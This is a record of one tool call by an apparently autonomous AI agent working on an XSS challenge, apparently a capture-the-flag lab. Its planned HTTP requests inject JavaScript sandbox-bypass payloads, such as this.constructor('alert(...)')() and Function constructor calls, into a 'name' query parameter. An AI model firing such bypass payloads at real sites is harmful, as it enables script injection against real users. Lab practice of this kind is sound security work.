# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 用constructor间接调用alert绕过沙箱属性限制，并用browser检查隐藏JS

## Params

```json
{"@action":"tool_compose","human_readable_thought":"用constructor间接调用alert绕过沙箱属性限制，并用browser检查隐藏JS","identifier":"eval_bypass_sandbox","next_movements":[{"id":"xss_payload_construction","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"constructor_alert\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试this.constructor间接执行alert绕过沙箱：GET /page?name=this.constructor('alert(\\'XSS\\')')()\",\"depends_on\":[]},{\"call_id\":\"function_ctor\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试Function构造函数调用alert：GET /page?name=Function('alert','XSS')()\",\"depends_on\":[]},{\"call_id\":\"browser_eval_scripts\",\"tool_name\":\"use_browser\",\"call_intent\":\"在浏览器中eval检查页面隐藏脚本、事件监听器和DOM XSS向量\",\"depends_on\":[]},{\"call_id\":\"dot_constructor\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试alert['constructor']变体：GET /page?name=alert.constructor('return alert')()('XSS')\",\"depends_on\":[]}]"}
```

